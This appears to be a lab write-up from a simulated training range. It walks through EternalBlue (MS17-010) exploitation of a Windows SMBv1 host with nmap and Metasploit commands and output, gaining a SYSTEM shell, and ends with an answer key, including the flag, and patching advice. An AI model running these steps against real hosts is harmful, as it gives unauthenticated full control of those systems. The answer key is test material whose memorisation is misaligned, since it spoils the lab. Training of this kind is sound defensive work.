# Lab 05 · EternalBlue (MS17-010): Identify, Exploit, Report

**Category:** Exploitation / SMB
**Target:** `10.10.10.12` (files01, Windows Server 2008 R2)
**Environment:** TechBiz Security Academy, simulated practice range (exploit fully simulated, no real host contacted)

## Objectives
- Confirm MS17-010 with an nmap script scan
- Run the module check before firing
- Run the simulated exploit and get a session
- Confirm the privilege level landed with
- Read the proof file on the target
- Record the remediation

## Methodology

### 1. Confirm the vulnerability
```bash
nmap --script smb-vuln-ms17-010 -p445 10.10.10.12
```
```
| smb-vuln-ms17-010:
|   VULNERABLE:
|   Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)
|   State: VULNERABLE
|   IDs: CVE:CVE-2017-0143 CVE:CVE-2017-0144 CVE:CVE-2017-0145
|   Risk factor: HIGH
```

### 2. Load the module and check before firing
```
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 10.10.10.12
check
```
```
[+] 10.10.10.12:445 - Host is likely VULNERABLE to MS17-010!
```
Running `check` before `exploit` is standard practice, because running it blind can crash the target.

### 3. Run the exploit
```
exploit
```
```
[+] ETERNALBLUE overwrite completed successfully (0xC000000D)!
[*] Meterpreter session 1 opened
```

### 4. Confirm privilege level
```
whoami
```
```
Server username: NT AUTHORITY\SYSTEM
```
EternalBlue achieves kernel-level code execution via the SMBv1 buffer overflow, landing directly at `SYSTEM`, the highest privilege level on the host, with zero credentials used.

### 5. Read the proof file
```
ls
cat proof.txt
```
```
files01 - Administrator desktop
TBS{ms17_010_system_shell}
```

### 6. Record remediation
```
remediation
```

## Answers
| Q | Question | Answer |
|---|---|---|
| q1 | CVE most associated with EternalBlue | `CVE-2017-0144` |
| q2 | SMB protocol version affected | `SMBv1` |
| q3 | Account landed as after exploitation | `SYSTEM` |
| q4 | Single most effective remediation | `patch` |
| q5 | Flag | `TBS{ms17_010_system_shell}` |

## Takeaways
- EternalBlue is what WannaCry and NotPetya used to spread. It needs no login and lands as SYSTEM, which is why it did so much damage.
- Always run the check first. This kind of bug can crash the service or the whole host.
- Remediation is straightforward and highly effective: patch (MS17-010), and disable SMBv1 entirely wherever it isn't a hard dependency. It should not be running on any modern network.
